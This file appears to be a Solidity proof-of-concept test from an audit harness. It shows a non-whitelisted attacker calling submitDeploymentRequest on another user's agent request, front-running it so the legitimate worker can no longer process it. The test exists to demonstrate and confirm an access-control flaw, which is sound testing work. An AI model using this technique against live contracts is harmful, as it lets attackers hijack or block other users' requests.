// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_446_L05_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private victimA = address(0xA1);
    address private victimB = address(0xB2);
    address private worker = address(0xC3);
    address private attacker = address(0xD4);
    bytes32 private projectA = bytes32(uint256(1));
    bytes32 private projectB = bytes32(uint256(2));

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(victimA);
        blueprint.addWhitelistAddress(victimB);
        blueprint.addWhitelistAddress(worker);
        nft.mint(victimA, 1);
        nft.mint(victimB, 2);
    }

    function _createWhitelistRequest(
        address victim,
        bytes32 projectId,
        uint256 tokenId,
        string memory proposal,
        string memory url
    ) private returns (bytes32) {
        vm.prank(victim);
        return blueprint.createAgentWithWhitelistUsers(projectId, proposal, address(0), url, tokenId);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _setup();

        bytes32 reqA = _createWhitelistRequest(victimA, projectA, 1, "proposalA", "urlA");
        bytes32 reqB = _createWhitelistRequest(victimB, projectB, 2, "proposalB", "urlB");

        vm.prank(worker);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectA, reqA)
        );
        assertTrue(okBefore, "legitimate pickup before attack failed");

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectB, reqB);

        vm.prank(worker);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectB, reqB)
        );
        assertFalse(okAfter, "legitimate pickup after attack succeeded");
    }
}
